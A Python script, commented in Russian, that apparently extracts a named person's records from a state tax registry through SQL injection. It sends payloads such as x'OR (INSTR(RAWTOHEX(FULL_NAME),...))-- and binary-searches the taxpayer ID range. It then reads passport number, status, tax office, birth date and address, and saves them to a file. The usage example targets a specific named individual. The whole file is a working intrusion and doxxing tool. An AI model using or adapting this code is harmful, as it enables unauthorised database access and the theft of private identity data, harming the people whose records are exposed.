"""Быстрый скан субъекта ЕГРЗ по ФИО (F-14).

Три шага:
1. Поиск УНП: условие по hex ФИО внутри `x'OR (...)--` ищет строку реестра
   по фамилии/полному имени; если приложение отдаёт карточку, УНП берётся
   из тела ответа (один запрос). Иначе — двоичный поиск УНП по диапазону.
2. Чтение строки реестра (область видимости запроса приложения, индекс по
   UNP): ФИО, паспорт, CLN, статус, код ИМНС, дата обновления.
3. Опционально — пара полей декларации (DROZHD, VPADRES) из TNS04001
   (тяжёлые: полный просмотр таблицы в каждой пробе).

    python3 tools/grp/quick_scan.py "Логойко Антон Юрьевич"
    python3 tools/grp/quick_scan.py "Логойко Антон Юрьевич" --decl
"""
import json
import os
import re
import sys
import time
from concurrent.futures import ThreadPoolExecutor

sys.path.insert(0, os.path.dirname(os.path.abspath(__file__)))
from agg import raw_condition  # noqa: E402
from cporacle import post_raw  # noqa: E402
import dossier_full as df  # noqa: E402
import person_all as pa  # noqa: E402

ROOT = pa.ROOT
FIELD_RE = re.compile(r'"([^"]{0,80})"')
REGISTRY = ['FULL_NAME', 'PASP', 'CLN', 'STATE', 'IMNS', 'UPDATE_DATE']


def hex_cp1251(text):
    return text.encode('cp1251', 'replace').hex().upper()


def card_probe(fio, unp_payload, timeout=240):
    """Один запрос: тело ответа приложения (канал карточек)."""
    raw = post_raw(unp_payload.encode('cp1251', 'replace'),
                   fio=fio.encode('utf-8'), timeout=timeout)
    text = raw.decode('utf-8', 'replace')
    ok = '//OK[' in text
    body = text[text.find('['):text.rfind(']') + 1] if '[' in text else ''
    fields = FIELD_RE.findall(body)
    return ok, len(raw), fields, text


def next_unp(value):
    digits = list(value)
    for i in range(len(digits) - 1, -1, -1):
        if digits[i] != '9':
            digits[i] = str(int(digits[i]) + 1)
            for j in range(i + 1, len(digits)):
                digits[j] = '0'
            return ''.join(digits)
    return None


def in_range(hex_prefix, lo, hi, timeout=240):
    cond = ("INSTR(RAWTOHEX(FULL_NAME),'%s') AND UNP BETWEEN '%s' AND '%s'"
            % (hex_prefix, lo, hi))
    payload = "x'OR (%s)--" % cond
    if len(payload.encode('utf-8')) > 99:
        raise ValueError('условие длиннее лимита: %d' % len(payload))
    ok, n, elapsed = raw_condition(cond, timeout=timeout)
    return ok, elapsed


def find_unp_by_surname(surname_hex, t0):
    """Двоичный поиск УНП по диапазону: находит строку с такой фамилией."""
    lo, hi = '000000000', '999999999'
    step = 0
    while lo < hi:
        mid_n = (int(lo) + int(hi)) // 2
        mid = '%09d' % mid_n
        ok, elapsed = in_range(surname_hex, lo, mid)
        step += 1
        print('  [%2d] %s..%s → %s (%.0f с) всего %.0f с'
              % (step, lo, mid, 'ЕСТЬ' if ok else 'нет', elapsed, time.time() - t0),
              flush=True)
        if ok:
            hi = mid
        else:
            nxt = next_unp(mid)
            if nxt is None:
                break
            lo = nxt
    return lo


def read_registry(unp, fio):
    """Строка реестра: поля читаются из области видимости запроса (индекс)."""
    out = {}
    with ThreadPoolExecutor(max_workers=6) as pool:
        values = list(pool.map(lambda col: df.read_expr(unp, fio, col), REGISTRY))
    for col, value in zip(REGISTRY, values):
        out[col] = value
    return out


def main():
    fio = sys.argv[1]
    want_decl = '--decl' in sys.argv
    t0 = time.time()
    parts = fio.split()
    surname = parts[0]
    surname_hex = hex_cp1251(surname)
    full_hex = hex_cp1251(fio)
    print('ФИО: %s' % fio)
    print('hex фамилии: %s' % surname_hex, flush=True)

    unp = None
    # 1. карточка по условию с полным именем — один запрос
    for label, hexname in (('полное имя', full_hex), ('фамилия', surname_hex)):
        payload = "x'OR (INSTR(RAWTOHEX(FULL_NAME),'%s'))--" % hexname
        try:
            ok, size, fields, text = card_probe(fio, payload)
        except Exception as exc:  # noqa: BLE001
            print('карточка (%s): ошибка %s' % (label, exc), flush=True)
            continue
        print('карточка (%s): %d B, полей %d %s'
              % (label, size, len(fields), fields[-4:] if fields else ''), flush=True)
        if ok and fields:
            for candidate in reversed(fields):
                if re.fullmatch(r'\d{9}', candidate):
                    unp = candidate
                    break
        if unp:
            break

    # 2. иначе — двоичный поиск УНП по фамилии
    if not unp:
        print('ищу УНП двоичным поиском по фамилии…', flush=True)
        unp = find_unp_by_surname(surname_hex, t0)
        print('кандидат УНП: %s' % unp, flush=True)

    # 3. строка реестра
    registry = read_registry(unp, fio)
    print('реестр:', json.dumps(registry, ensure_ascii=False), flush=True)
    if registry.get('FULL_NAME') and registry['FULL_NAME'] != fio:
        print('ВНИМАНИЕ: ФИО в реестре отличается: %r' % registry['FULL_NAME'])

    out = {'unp': unp, 'requested_name': fio, 'registry': registry}
    if want_decl:
        decl = {}
        for col in ('DROZHD', 'VPADRES'):
            decl[col] = df.read_expr(unp, fio, df.sub_expr('TNS04001', col))
            print('TNS04001 %-9s %s' % (col, decl[col]), flush=True)
        out['declaration'] = decl

    out['requests'] = pa.STATS['requests']
    out['seconds'] = round(time.time() - t0, 1)
    path = os.path.join(ROOT, 'data', 'grp', 'quick_%s.json' % unp)
    with open(path, 'w', encoding='utf-8') as fh:
        json.dump(out, fh, ensure_ascii=False, indent=1)
    print('записано:', path)


if __name__ == '__main__':
    main()
